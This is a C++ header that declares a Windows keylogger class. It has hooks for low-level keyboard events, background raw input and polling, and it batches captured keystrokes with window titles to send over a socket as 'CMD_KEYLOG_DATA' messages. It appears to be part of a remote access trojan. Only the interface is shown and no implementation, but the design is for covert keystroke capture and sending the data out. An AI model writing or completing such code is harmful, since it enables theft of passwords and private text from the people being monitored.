#pragma once

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <winsock2.h>
#include <windows.h>

#include <atomic>
#include <condition_variable>
#include <cstdint>
#include <mutex>
#include <string>
#include <thread>
#include <vector>

namespace sec {

struct KeylogEvent {
    std::string timestamp;
    std::string window_title;
    std::string text;
};

// V1: WH_KEYBOARD_LL 低级键盘钩子；V2: Raw Input + RIDEV_INPUTSINK。
// 两条路径都在独立工作线程内安装、泵消息和批量推送 CMD_KEYLOG_DATA，
// 回调本身只做轻量转换和入队，不进行可能会超时的管道/网络等待。
class Keylogger {
public:
    Keylogger() = default;
    ~Keylogger();
    Keylogger(const Keylogger&) = delete;
    Keylogger& operator=(const Keylogger&) = delete;

    bool Start(SOCKET sock, uint32_t session_id, uint32_t req_id,
               bool use_raw_input, bool use_polling, std::string& error);
    void Stop();
    bool IsRunning() const { return running_.load(); }

    void PushEvent(const KeylogEvent& event);
    void Flush();
    static void WINAPI OnLowLevelKey(DWORD vk, DWORD scan, DWORD flags);

private:
    void RunLowLevel();
    void RunRawInput();
    void RunPolling();
    void MarkStartResult(bool ok, const std::string& error);
    static LRESULT CALLBACK RawWndProc(HWND hwnd, UINT msg, WPARAM wparam, LPARAM lparam);

    SOCKET sock_ = INVALID_SOCKET;
    uint32_t session_id_ = 0;
    uint32_t req_id_ = 0;
    bool use_raw_input_ = false;
    bool use_polling_ = false;
    std::atomic<bool> running_{false};
    std::thread worker_;
    DWORD worker_tid_ = 0;
    HWND raw_hwnd_ = nullptr;

    std::mutex queue_mtx_;
    std::vector<KeylogEvent> queue_;

    std::mutex start_mtx_;
    std::condition_variable start_cv_;
    bool start_done_ = false;
    bool start_ok_ = false;
    std::string start_error_;
};

} // namespace sec
